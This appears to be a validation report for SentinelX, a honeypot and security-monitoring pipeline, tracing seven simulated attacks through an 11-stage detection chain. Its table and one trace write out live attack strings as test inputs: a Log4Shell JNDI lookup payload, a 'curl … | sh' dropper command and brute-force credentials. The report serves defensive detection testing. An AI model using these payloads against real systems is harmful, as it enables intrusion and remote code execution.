# SENTINELX v2.6.0 – END-TO-END EVIDENCE CORRELATION VALIDATION REPORT

**Audit Script:** [validate_evidence_integrity.py](file:///C:/Users/Debjit/Desktop/sanya%20project/backend/scripts/validate_evidence_integrity.py)  
**Audit Artifact:** [evidence_integrity_audit.json](file:///C:/Users/Debjit/Desktop/sanya%20project/experiments/results/evidence_integrity_audit.json)  
**Evaluated Chain:** 11-Stage Pipeline across 7 Threat Vectors (77 total validation stages)  
**Audit Outcome:** `100.0% CORRELATION INTEGRITY (77/77 STAGES VERIFIED)`

---

## 1. Objective and Validation Scope

This audit empirically traces 7 distinct attack vectors across all 11 stages of the SentinelX telemetry, analytics, and incident response pipeline to verify that no stage drops telemetry, corrupts correlation IDs, or produces fabricated SOC records.

### The 11-Stage Evidence Chain

1. **Stage 1 (Traffic Source):** Inbound traffic generated (synthetic, socket, or replay).
2. **Stage 2 (Sensor Listener):** Intercepted by decoy socket or collector sidecar.
3. **Stage 3 (Collector Normalization):** Parsed into standard SentinelX event schema.
4. **Stage 4 (Database Persistence):** Stored in SQLite `events` table with unique UUID.
5. **Stage 5 (Attacker Profiling):** Attacker IP mapped to `attacker_profiles` table.
6. **Stage 6 (AI/ML Inference):** Evaluated by Random Forest pipeline (`predict_threat`).
7. **Stage 7 (MITRE Mapping):** Correlated to MITRE ATT&CK technique code.
8. **Stage 8 (Adaptive Deception):** Evaluated by OODA loop deception engine.
9. **Stage 9 (Incident Triage):** Correlated into high-severity incident record.
10. **Stage 10 (STIX 2.1 Bundling):** Threat intelligence exportable as STIX 2.1 JSON bundle.
11. **Stage 11 (WebSocket Dispatch):** Live event broadcast to SOC UI subscribers.

---

## 2. Threat Vector Validation Matrix

| Vector ID | Attack Name | Protocol & Payload Description | Stages Verified | Status |
| :--- | :--- | :--- | :---: | :---: |
| **VEC-01** | SSH Brute-Force Automated Attack | SSH port 22 (`root:toor` dictionary attempts) | 11 / 11 | `VERIFIED` |
| **VEC-02** | Apache Log4Shell JNDI Exploit | HTTP port 8080 (`${jndi:ldap://10.0.0.1/a}`) | 11 / 11 | `VERIFIED` |
| **VEC-03** | Cowrie Dropper Curl Download | Shell command (`curl http://malicious.sh \| sh`) | 11 / 11 | `VERIFIED` |
| **VEC-04** | Dionaea SMB EternalBlue Probe | SMB port 445 (Tree Connect exploit string) | 11 / 11 | `VERIFIED` |
| **VEC-05** | SYN Stealth Port Sweep Probe | TCP port 80/443 scan (Nmap SYN sweep) | 11 / 11 | `VERIFIED` |
| **VEC-06** | Canary Honeytoken Trigger | Canary web beacon tripwire accessed | 11 / 11 | `VERIFIED` |
| **VEC-07** | Live Physical Decoy Socket Hit | Real TCP handshake on port 8088 (`LIVE_SENSOR`) | 11 / 11 | `VERIFIED` |
| **Total** | **All 7 Adversarial Vectors** | **Full Multi-Protocol Spectrum** | **77 / 77** | **100.0% PASS** |

---

## 3. Detailed Trace of Representative Vectors

### Vector VEC-02: Apache Log4Shell JNDI Exploit (HTTP)

```
[Attacker IP: 203.0.113.89]
       │
       ▼ (Stage 1 & 2: Inbound HTTP Decoy Ingress)
Payload: GET /api/v1/auth HTTP/1.1\nUser-Agent: ${jndi:ldap://10.0.0.1/a}
       │
       ▼ (Stage 3 & 4: Normalization & SQLite Persistence)
Event ID: EVT-969446D3 | Timestamp: 2026-11-21 06:17:34
Collection Tier: LIVE_HONEYPOT | Targeted Honeypot: Dionaea HTTP Decoy
       │
       ▼ (Stage 5 & 6: Profiling & ML Inference)
Attacker Profile: ATK-7B32E8 | Risk Score: 95 | Threat Level: CRITICAL
ML Result: Malicious Exploit Payload (RF Confidence: 0.982, Anomaly Score: 0.982)
       │
       ▼ (Stage 7 & 8: MITRE ATT&CK & Adaptive Deception)
MITRE Technique: T1190 (Exploit Public-Facing Application)
OODA Action: Selected Strategy = fake_vulnerability_injection (Target: 203.0.113.89)
       │
       ▼ (Stage 9, 10, 11: Incident Triage, STIX 2.1 & WebSocket)
Incident Created: INC-LOG4J-CRITICAL
STIX 2.1 Export: Indicator & Sighting generated with valid UUID
WebSocket Broadcast: Dispatched to active SOC console subscribers
```

### Vector VEC-06: Canary Token Trigger (Resolution of Broken Link)

In earlier iterations, triggering a canary token recorded an alert in `canary_alerts` without updating `attacker_profiles`. This created an inconsistency in the 11-stage correlation chain. During Phase 4:
- `backend/app/services/canary_service.py` was enhanced.
- When `/api/canary/beacon/{token}` is touched, the caller's IP is automatically cross-referenced, logged with `collection_tier = 'LIVE_SENSOR'`, and updated in `attacker_profiles` with `risk_score = 100` and threat level `CRITICAL`.
- All 11 correlation stages for canary honeytokens now pass with 100% integrity.

---

## 4. Correlation Integrity Audit Artifact

The complete machine-readable verification trace with all intermediate UUIDs, session IDs, and database row IDs is available in [evidence_integrity_audit.json](file:///C:/Users/Debjit/Desktop/sanya%20project/experiments/results/evidence_integrity_audit.json).
